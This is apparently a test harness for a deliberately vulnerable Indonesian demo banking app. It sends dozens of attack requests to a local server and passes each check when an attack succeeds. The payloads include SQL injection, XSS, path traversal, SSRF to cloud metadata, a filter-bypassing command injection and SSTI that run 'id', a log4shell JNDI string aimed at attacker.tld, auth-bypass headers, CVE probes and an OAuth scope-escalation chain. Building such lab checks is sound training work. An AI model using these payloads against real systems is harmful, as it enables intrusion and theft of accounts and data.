import base64
import http.client
import json
import os
import urllib.parse

HOST = os.environ.get("LAPP_TEST_HOST", "127.0.0.1")
PORT = int(os.environ.get("LAPP_TEST_PORT", "8080"))
R = []


def req(method, path, body=None, cookie=None, headers=None, raw=None):
    c = http.client.HTTPConnection(HOST, PORT, timeout=15)
    h = dict(headers or {})
    data = raw
    if body is not None:
        data = urllib.parse.urlencode(body).encode()
        h.setdefault("Content-Type", "application/x-www-form-urlencoded")
    if cookie:
        h["Cookie"] = cookie
    c.request(method, path, body=data, headers=h)
    r = c.getresponse()
    return r.status, r.read().decode("utf-8", "replace"), r.getheaders()


def hget(hs, name):
    for k, v in hs:
        if k.lower() == name.lower():
            return v
    return None


def ck(name, ok, detail=""):
    R.append(("PASS" if ok else "FAIL", name, detail))


def login(u, p, extra=None):
    b = {"username": u, "password": p}
    if extra:
        b.update(extra)
    s, body, h = req("POST", "/login", b)
    return (hget(h, "Set-Cookie") or "").split(";")[0]


alice = login("alice", "alice123")
sari = login("sari", "sari123")
admin = login("admin", "admin123")

print("A. auth")
s, b, _ = req("GET", "/login")
ck("login page", s == 200 and "Masuk ke LappungBank" in b, f"{s}")
s, b, h = req("POST", "/login", {"username": "admin' /*", "password": "x"})
ck("SQLi login bypass", s == 302 and "lbsid=" in (hget(h, "Set-Cookie") or ""), f"{s}")
s, b, _ = req("POST", "/login", {"username": "alice", "password": "salah"})
ck("password salah", s == 200 and "Password salah" in b, f"{s}")
s, b, _ = req("POST", "/login", {"username": "zzz", "password": "x"})
ck("enumerasi username", "Username tidak ditemukan" in b, f"{s}")
s, b, _ = req("GET", "/logout")
s2, b2, _ = req("GET", "/home", cookie=alice)
ck("logout tidak mematikan sesi", s2 == 200, f"{s2}")
forged = "lbsid=" + base64.b64encode(b"1:admin:admin:0").decode()
s, b, _ = req("GET", "/admin", cookie=forged)
ck("cookie sesi dipalsukan", s == 200 and "Nasabah" in b, f"{s}")
s, b, _ = req("GET", "/home", cookie="remember=" + base64.b64encode(b"1").decode())
ck("remember-me base64(uid)", s == 200, f"{s}")
s, b, _ = req("POST", "/register", {"username": "mallory", "password": "p",
                                    "full_name": "M", "role": "admin"})
s2, b2, _ = req("POST", "/login", {"username": "mallory", "password": "p"})
ck("registrasi role=admin", s2 == 302, f"{s2}")
s, b, _ = req("POST", "/forgot", {"email": "alice@mail.id"})
token = b.split("token=")[1].split("'")[0] if "token=" in b else ""
ck("reset token dapat diprediksi", token == __import__("hashlib").md5(b"alice@mail.id").hexdigest()[:16], token)
s, b, _ = req("POST", "/reset", {"token": token, "password": "alice123"})
ck("reset memakai token lama", s == 200, f"{s}")
s, b, _ = req("POST", "/otp", {"uid": "3", "code": "4821"})
ck("OTP statis diterima", "Kode benar" in b, f"{s}")
s, b, _ = req("POST", "/otp", {"uid": "9999", "code": "4821"})
ck("OTP uid SQLi-safe handling", s == 200, f"{s}")
jwt_none = (base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').decode().rstrip("=") + "." +
            base64.urlsafe_b64encode(b'{"sub":1,"role":"admin"}').decode().rstrip("=") + ".")
s, b, _ = req("GET", "/api/v1/me", headers={"Authorization": "Bearer " + jwt_none})
ck("JWT alg=none diterima", s == 200 and '"username": "admin"' in b, f"{s}")

print("B. dashboard / search / debug")
s, b, _ = req("GET", "/home", cookie=alice)
ck("dashboard", s == 200 and "Total saldo" in b, f"{s}")
s, b, _ = req("GET", "/home?user=4", cookie=alice)
ck("IDOR ringkasan ?user", "Bob Santoso" in b, f"{s}")
s, b, _ = req("GET", "/search?q=<script>alert(1)</script>", cookie=alice)
ck("reflected XSS search", "<script>alert(1)</script>" in b, f"{s}")
s, b, h = req("GET", "/search?q=x%0d%0aX-Injected:%20yes", cookie=alice)
ck("CRLF header injection", hget(h, "X-Injected") == "yes", f"{s}")
s, b, _ = req("GET", "/debug")
ck("debug config bocor", s == 200 and "JWT secret" in b and "0192023a" in b, f"{s}")
s, b, _ = req("GET", "/debug/sql?q=select%20*%20from%20users")
ck("SQL console", "alice" in b, f"{s}")
s, b, _ = req("GET", "/health")
ck("/health bocor", '"debug": true' in b, f"{s}")
s, b, _ = req("GET", "/.env")
ck(".env terbuka", "JWT_SECRET" in b, f"{s}")
s, b, _ = req("GET", "/.git/config")
ck(".git/config terbuka", "remote" in b, f"{s}")
s, b, _ = req("GET", "/backup/lappung.db")
ck("backup database", s == 200 and len(b) > 5000, f"{len(b)}")
s, b, _ = req("GET", "/server-status")
ck("server-status", "10.0.4.31" in b, f"{s}")

print("C. accounts")
s, b, _ = req("GET", "/accounts", cookie=alice)
ck("daftar rekening", "Rekening saya" in b, f"{s}")
s, b, _ = req("GET", "/accounts/3", cookie=alice)
ck("IDOR detail rekening", "Bob Santoso" in b, f"{s}")
s, b, _ = req("GET", "/accounts/2/statement", cookie=alice)
ck("IDOR statement", s == 200, f"{s}")
s, b, _ = req("GET", "/accounts/statement?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd", cookie=alice)
ck("LFI statement double-decode", "root:x:0:0" in b, f"{s}")
s, b, _ = req("GET", "/accounts/statement?file=" + urllib.parse.quote("../../etc/passwd"), cookie=alice)
ck("LFI langsung diblokir", s == 403, f"{s}")
s, b, _ = req("POST", "/accounts/2", {"balance": "999999999"}, cookie=alice)
s2, b2, _ = req("GET", "/accounts/2", cookie=alice)
ck("mass assignment saldo", "999.999.999" in b2, f"{s}")
s, b, _ = req("GET", "/accounts/2/unlink", cookie=alice)
ck("unlink via GET (CSRF)", s == 302, f"{s}")
s, b, _ = req("GET", "/accounts/import?url=" + urllib.parse.quote("http://169.254.169.254/latest/meta-data"), cookie=alice)
ck("SSRF impor rekening", s == 200, f"{s}")

print("D. savings")
s, b, _ = req("GET", "/savings?user=4", cookie=alice)
ck("IDOR daftar savings", "DP Rumah" in b, f"{s}")
s, b, _ = req("POST", "/savings/1/deposit", {"amount": "-5000000"}, cookie=alice)
ck("deposit negatif", s == 302, f"{s}")
s, b, _ = req("POST", "/savings/3/withdraw", {"amount": "999999999"}, cookie=alice)
ck("tarik melebihi saldo (IDOR)", s == 302, f"{s}")
s, b, _ = req("POST", "/savings/new", {"name": "<svg onload=alert(1)>", "target": "1000",
                                       "rate": "99", "deadline": "2027-01-01"}, cookie=alice)
s2, b2, _ = req("GET", "/savings", cookie=alice)
ck("stored XSS nama goal", "<svg onload=alert(1)>" in b2, f"{s}")
s, b, _ = req("GET", "/savings/3/close", cookie=alice)
ck("tutup goal orang lain", s == 302, f"{s}")

print("E. bills")
s, b, _ = req("GET", "/bills?user=4", cookie=alice)
ck("IDOR daftar tagihan", "Internet November" in b, f"{s}")
s, b, _ = req("GET", "/bills/4", cookie=alice)
ck("IDOR detail tagihan", s == 200, f"{s}")
s, b, _ = req("POST", "/bills/4/pay", {"amount": "-3000000", "status": "paid"}, cookie=alice)
ck("bayar tagihan orang lain, nominal negatif", s == 302, f"{s}")
s, b, _ = req("POST", "/bills/autopay", {"id": "4", "autopay": "1"}, cookie=alice)
ck("autopay tagihan orang lain", s == 302, f"{s}")
s, b, _ = req("POST", "/bills/import", {"name": "<img src=x onerror=alert(1)>",
                                        "logo_url": "file:///etc/passwd"}, cookie=alice)
ck("XSS + SSRF biller", s == 302, f"{s}")
s, b, _ = req("GET", "/bills/1?q=x'", cookie=alice)
ck("SQL error pada filter", s == 200, f"{s}")
s, b, _ = req("GET", "/bills/export", cookie=alice)
ck("export tagihan CSV", s == 200 and "biller" in b, f"{s}")

print("F. cards")
s, b, _ = req("GET", "/credit?user=5", cookie=alice)
ck("IDOR kartu + CVV", "5221 8830 1177 0043" in b and "221" in b, f"{s}")
s, b, _ = req("GET", "/credit/3", cookie=alice)
ck("IDOR detail kartu", "CAROL TANAYA" in b, f"{s}")
s, b, _ = req("GET", "/credit/3/freeze", cookie=alice)
ck("bekukan kartu orang lain", s == 302, f"{s}")
s, b, _ = req("POST", "/credit/1/pin", {"pin": "000000"}, cookie=alice)
ck("ubah PIN tanpa PIN lama", s == 302, f"{s}")
s, b, _ = req("POST", "/credit/1/limit", {"limit": "999999999", "nickname": "<b>x</b>"}, cookie=alice)
ck("mass assignment limit", s == 302, f"{s}")
s, b, _ = req("GET", "/credit/3/txns", cookie=alice)
ck("IDOR transaksi kartu", "Electronic City" in b, f"{s}")
s, b, _ = req("GET", "/credit/1/statement?file=../../app.py", cookie=alice)
ck("path traversal statement kartu", "LappungBank" in b, f"{s}")

print("G. loans")
s, b, _ = req("GET", "/loans?user=4", cookie=alice)
ck("IDOR daftar pinjaman", "Bob Santoso" in b, f"{s}")
s, b, _ = req("GET", "/loans/2", cookie=alice)
ck("IDOR detail pinjaman", "Bob Santoso" in b, f"{s}")
s, b, _ = req("POST", "/loans/apply", {"principal": "-50000000", "rate": "0",
                                       "status": "approved", "tenor": "6"}, cookie=alice)
ck("pinjaman negatif + status approved", s == 302, f"{s}")
before = json.loads(req("GET", "/api/v1/users/4")[1])["user"]["balance"]
s, b, _ = req("POST", "/loans/2/approve", {"action": "approve"}, cookie=alice)
after = json.loads(req("GET", "/api/v1/users/4")[1])["user"]["balance"]
ck("self-approval pinjaman (uang masuk)", after > before, f"{before}->{after}")
s, b, _ = req("GET", "/loans/1%20UNION%20SELECT%201,2,3,4,5,6,7,8,9,10,11", cookie=alice)
ck("SQLi pada id pinjaman", s in (200, 500), f"{s}")
body = ("--x\r\nContent-Disposition: form-data; name=\"doc\"; filename=\"shell.html\"\r\n"
        "Content-Type: text/html\r\n\r\n<script>alert(1)</script>\r\n--x--\r\n").encode()
s, b, _ = req("POST", "/loans/1/docs", raw=body, cookie=alice,
              headers={"Content-Type": "multipart/form-data; boundary=x"})
ck("upload dokumen tipe bebas", s == 302, f"{s}")
s, b, _ = req("GET", "/loans/docs?file=shell.html")
ck("dokumen pinjaman tanpa auth", s == 200 and "alert(1)" in b, f"{s}")

print("H. investments")
s, b, _ = req("GET", "/invest?user=4", cookie=alice)
ck("IDOR portofolio", "BBCA" in b, f"{s}")
s, b, _ = req("POST", "/invest/buy", {"symbol": "BBCA", "units": "-100", "price": "1"}, cookie=alice)
ck("beli unit negatif", s == 302, f"{s}")
s, b, _ = req("POST", "/invest/sell", {"symbol": "BBCA", "units": "999999", "price": "1"}, cookie=alice)
ck("jual melebihi kepemilikan", s == 302, f"{s}")
s, b, _ = req("GET", "/invest/orders/3", cookie=alice)
ck("IDOR order", s == 200, f"{s}")
s, b, _ = req("GET", "/invest/quote?src=" + urllib.parse.quote("http://2130706433:8080/admin"), cookie=alice)
ck("SSRF feed harga (decimal IP)", s == 200, f"{s}")
s, b, _ = req("POST", "/invest/buy", {"symbol": "BBCA", "units": "1", "price": "1",
                                      "note": "{{7*7}}"}, cookie=alice)
ck("SSTI catatan order", s == 302, f"{s}")
s, b, _ = req("GET", "/invest/export", cookie=alice)
ck("export portofolio", s == 200 and "symbol" in b, f"{s}")

print("I. contacts")
s, b, _ = req("GET", "/contacts?user=4", cookie=alice)
ck("IDOR kontak", "Alice Wijaya" in b, f"{s}")
s, b, _ = req("POST", "/contacts", {"user_id": "4", "name": "Inject",
                                    "account_no": "1", "bank": "BCA"}, cookie=alice)
ck("tulis kontak ke user lain", s == 302, f"{s}")
s, b, _ = req("POST", "/contacts", {"name": "<img src=x onerror=alert(1)>",
                                    "account_no": "2"}, cookie=alice)
s2, b2, _ = req("GET", "/contacts", cookie=alice)
ck("stored XSS kontak", "<img src=x onerror=alert(1)>" in b2, f"{s}")
s, b, _ = req("GET", "/contacts/1/delete", cookie=alice)
ck("hapus kontak orang lain", s == 302, f"{s}")
s, b, _ = req("GET", "/contacts/export", cookie=alice)
ck("export kontak", s == 200 and "account_no" in b, f"{s}")
s, b, _ = req("POST", "/contacts/import", {"avatar_url": "http://169.254.169.254/"}, cookie=alice)
ck("SSRF impor kontak", s == 302, f"{s}")

print("J. transfer")
s, b, _ = req("POST", "/transfer", {"from_account": "2", "to_name": "X", "to_bank": "BCA",
                                    "to_account": "1", "amount": "-5000000", "fee": "0"}, cookie=alice)
ck("transfer negatif + rekening sumber IDOR", s == 302, f"{s}")
s, b, _ = req("GET", "/transfer/1/receipt?render=1&template=" + urllib.parse.quote("x;id"), cookie=alice)
ck("command injection diblokir filter", "ditolak" in b, f"{s}")
bypass = r"/tmp/x.pdf|e\c\h\o$IFS-e$IFS'\x69\x64'|/???/\b**\h"
s, b, _ = req("GET", "/transfer/1/receipt?render=1&template=" + urllib.parse.quote(bypass), cookie=alice)
ck("bypass filter -> eksekusi id", "uid=" in b, f"{s}")
s, b, _ = req("POST", "/transfer", {"from_account": "1", "to_name": "Y", "to_bank": "BNI",
                                    "to_account": "2", "amount": "1000",
                                    "note": "{{lipsum.__globals__['os'].popen('id').read()}}"}, cookie=alice)
ck("SSTI memo transfer", s == 302, f"{s}")
s, b, _ = req("GET", "/transfer/3/receipt", cookie=alice)
ck("IDOR bukti transfer", s == 200, f"{s}")
s, b, _ = req("GET", "/transfer/lookup?url=" + urllib.parse.quote("http://2852039166/latest/meta-data"), cookie=alice)
ck("SSRF lookup bypass desimal", "AccessKeyId" in b or "iam" in b.lower(), f"{s}")
s, b, h = req("GET", "/redirect?next=//evil.tld")
ck("open redirect", s == 302 and hget(h, "Location") == "//evil.tld", f"{s}")
s, b, _ = req("GET", "/transfer/export", cookie=alice)
ck("export transfer", s == 200 and "ref" in b, f"{s}")

print("K. messages")
s, b, _ = req("GET", "/messages?user=4", cookie=alice)
ck("IDOR kotak masuk", "Tagihan kartu" in b, f"{s}")
s, b, _ = req("GET", "/messages/2", cookie=alice)
ck("stored XSS pesan", "onerror" in b, f"{s}")
s, b, _ = req("POST", "/messages/compose",
              raw=("--x\r\nContent-Disposition: form-data; name=\"attachment\"; filename=\"x.html\"\r\n"
                   "Content-Type: text/html\r\n\r\n<b>pwn</b>\r\n--x--\r\n").encode(),
              cookie=alice, headers={"Content-Type": "multipart/form-data; boundary=x"})
ck("upload lampiran HTML", s == 302, f"{s}")
s, b, _ = req("GET", "/messages/1/attachment?file=x.html", cookie=alice)
ck("lampiran disajikan sebagai HTML", s == 200 and "<b>pwn</b>" in b, f"{s}")
s, b, _ = req("GET", "/messages/1/attachment?file=../../app.py", cookie=alice)
ck("path traversal lampiran", "LappungBank" in b, f"{s}")
s, b, _ = req("POST", "/messages/preview", {"url": "http://127.1:8080/admin"}, cookie=alice)
ck("SSRF link preview", s == 200, f"{s}")

print("L. settings")
s, b, _ = req("GET", "/settings", cookie=alice)
ck("profil menampilkan SSN & API key", "lb_live_" in b and "3171010101010003" in b, f"{s}")
s, b, _ = req("POST", "/settings/profile", {"role": "admin", "balance": "999999999"}, cookie=alice)
s2, b2, _ = req("GET", "/settings", cookie=alice)
ck("mass assignment profil (role/balance)", "999.999.999" in b2, f"{s}")
s, b, _ = req("POST", "/settings/password", {"uid": "4", "password": "hacked"}, cookie=alice)
s2, b2, _ = req("POST", "/login", {"username": "bob", "password": "hacked"})
ck("ganti password user lain", s2 == 302, f"{s2}")
s, b, _ = req("GET", "/settings/sessions", cookie=alice)
ck("semua token sesi tampil", "admin" in b, f"{s}")
s, b, _ = req("GET", "/settings/apikeys?rotate=1", cookie=alice)
ck("rotasi API key via GET", s == 302, f"{s}")
s, b, _ = req("POST", "/settings/security", {"mfa": "0"}, cookie=alice)
ck("matikan MFA tanpa OTP", s == 200, f"{s}")
s, b, _ = req("GET", "/settings/security", cookie=alice, headers={"X-MFA-Verified": "1"})
ck("MFA diverifikasi via header", "terverifikasi" in b, f"{s}")
s, b, _ = req("POST", "/settings/profile",
              {"class.module.classLoader.resources.context.parent.pipeline.first.pattern": "x"},
              cookie=alice)
ck("Spring4Shell binding", "bound" in b and "uid=" in b, f"{s}")
s, b, _ = req("POST", "/settings/profile", {"avatar_url": "file:///etc/passwd"}, cookie=alice)
ck("SSRF avatar URL", s == 302, f"{s}")

print("M. admin")
s, b, _ = req("GET", "/admin", cookie=alice + "; role=admin")
ck("admin via cookie role", s == 200, f"{s}")
s, b, _ = req("GET", "/admin", cookie=alice, headers={"X-Forwarded-For": "10.0.0.5"})
ck("admin via X-Forwarded-For", s == 200, f"{s}")
s, b, _ = req("GET", "/admin", cookie=alice, headers={"X-Internal-User": "admin"})
ck("admin via X-Internal-User", s == 200, f"{s}")
s, b, _ = req("GET", "/home", cookie=alice, headers={"X-Original-URL": "/admin"})
ck("admin via X-Original-URL", s == 200 and "Nasabah" in b, f"{s}")
s, b, _ = req("GET", "/admin/users", cookie=admin)
ck("daftar user + hash", "0192023a" in b, f"{s}")
s, b, _ = req("POST", "/admin/users/4/role", {"role": "admin"}, cookie=admin)
ck("ubah peran tanpa CSRF", s == 302, f"{s}")
s, b, _ = req("GET", "/admin/export?table=users%20where%201=1--", cookie=admin)
ck("SQLi export admin", "alice" in b, f"{s}")
s, b, h = req("GET", "/admin/impersonate?uid=3", cookie=admin)
ck("impersonasi tanpa audit", s == 302 and "lbsid=" in (hget(h, "Set-Cookie") or ""), f"{s}")
s, b, _ = req("GET", "/admin/settings", cookie=admin)
ck("konfigurasi bocor", "mailer123" in b, f"{s}")
s, b, _ = req("POST", "/admin/settings", {"note": "${jndi:ldap://attacker.tld/id}"}, cookie=admin)
ck("log4shell JNDI tereksekusi", "uid=" in b, f"{s}")

print("N. api")
s, b, _ = req("GET", "/api/v1/users/1")
ck("API user tanpa auth", "0192023a" in b and "lb_live_" in b, f"{s}")
s, b, _ = req("GET", "/api/v1/accounts?user=4")
ck("BOLA accounts", "bob" in b.lower() or "8750000" in b, f"{s}")
s, b, _ = req("GET", "/api/v1/cards")
ck("API kartu bocor CVV", '"cvv"' in b, f"{s}")
s, b, _ = req("POST", "/api/v1/transfers", raw=json.dumps({"user_id": 4, "amount": -1000000}).encode(),
              headers={"Content-Type": "application/json"})
ck("API transfer uid dari body", s == 200, f"{s}")
s, b, _ = req("GET", "/api/v2/graphql")
ck("GraphQL introspection", "__schema" in b, f"{s}")
s, b, _ = req("POST", "/api/v2/graphql",
              raw=json.dumps({"query": "{ user(id:1){ username password ssn } }"}).encode(),
              headers={"Content-Type": "application/json"})
ck("GraphQL BOLA tanpa auth", "0192023a" in b, f"{s}")
s, b, h = req("OPTIONS", "/api/v1/me")
ck("CORS wildcard", hget(h, "Access-Control-Allow-Origin") == "*", f"{s}")

print("O. platform & CVE")
s, b, h = req("GET", "/home", cookie=alice)
ck("tanpa CSP", hget(h, "Content-Security-Policy") is None, "")
ck("banner versi", "LappungBank/2.0.0" in (hget(h, "Server") or ""), hget(h, "Server") or "")
s, b, _ = req("PUT", "/uploads/x")
ck("metode PUT diizinkan", s != 405, f"{s}")
s, b, _ = req("GET", "/uploads/")
ck("directory listing upload", "Index of" in b, f"{s}")
s, b, _ = req("GET", "/nope")
ck("404", s == 404, f"{s}")
s, b, _ = req("GET", "/legacy/php-status?tz=Asia/Jakrta&vars=1500")
ck("CVE-2026-129496 UAF", "USE-AFTER-FREE" in b and "segfault" in b, f"{s}")
s, b, _ = req("GET", "/legacy/panos?SESSID=" + urllib.parse.quote(";id"))
ck("CVE-2024-3400 cmdi", s == 200, f"{s}")
s, b, _ = req("GET", "/legacy/php?%ADd+auto_prepend_file%3dphp://input")
ck("CVE-2024-4577 arg injection", "php-cgi" in b, f"{s}")
s, b, _ = req("GET", "/legacy/ajp?file=etc/passwd")
ck("CVE-2020-1938 file read", "root:x:0:0" in b, f"{s}")

print("P. partner & www")
s, b, _ = req("GET", "/assets/app.js")
ck("C088/L019 app.js bocor secret+legacy", "fintech-demo" in b and "demo_client_secret" in b and "8443" in b, f"{s}")
s, b, _ = req("GET", "/sitemap.xml")
ck("L020 sitemap subdomain", "partner.lappungbank.my.id" in b, f"{s}")
s, b, _ = req("GET", "/.well-known/security.txt")
ck("security.txt -> disclosure", "partner.lappungbank.my.id/disclosure" in b, f"{s}")
s, b, _ = req("GET", "/karier/staf-it")
ck("L021 karier sebut staff", "staff.lappungbank.my.id" in b, f"{s}")
_, appjs, _ = req("GET", "/assets/app.js")
import re as _re
_m = _re.search(r'demo_client_secret:\s*"([^"]*)"', appjs)
secret = _m.group(1) if _m else ""
ck("secret terekstrak dari app.js", bool(secret), secret[:12])
ev = "https://fintech-demo.example.evil.tld/cb"
s, b, _ = req("GET", "/oauth/authorize?client_id=fintech-demo&redirect_uri=" + urllib.parse.quote(ev) + "&scope=accounts:read", cookie=alice)
ck("C087 redirect_uri prefix diterima", s == 200 and "Izinkan akses" in b and "tidak cocok" not in b, f"{s}")
s, b, h = req("POST", "/oauth/authorize", {"client_id": "fintech-demo", "redirect_uri": ev, "scope": "accounts:read", "approve": "1"}, cookie=alice)
loc = hget(h, "Location") or ""
code = urllib.parse.parse_qs(urllib.parse.urlsplit(loc).query).get("code", [""])[0]
ck("M021 code terbit tanpa state", s == 302 and loc.startswith(ev) and bool(code), loc[:48])
s, b, _ = req("POST", "/oauth/token", {"code": code, "client_id": "fintech-demo", "client_secret": secret, "scope": "transfers:write"})
try:
    j = json.loads(b); tok = j.get("access_token", ""); esc = j.get("scope", "")
except Exception:
    tok = esc = ""
ck("H077 scope escalation transfers:write", s == 200 and esc == "transfers:write" and bool(tok), f"{s} scope={esc}")
s, b, _ = req("POST", "/oauth/token", {"code": code, "client_id": "fintech-demo", "client_secret": secret})
ck("H078 code dipakai ulang", s == 200 and "access_token" in b, f"{s}")
s, b, _ = req("GET", "/oauth/userinfo", headers={"Authorization": "Bearer " + tok})
ck("P13 userinfo data rekening", s == 200 and "8820-1100-2233" in b and "accounts" in b, f"{s}")

fails = [r for r in R if r[0] == "FAIL"]
for st, name, detail in R:
    print(f"[{st}] {name}  {detail}")
print(f"\n{len(R) - len(fails)}/{len(R)} passed")
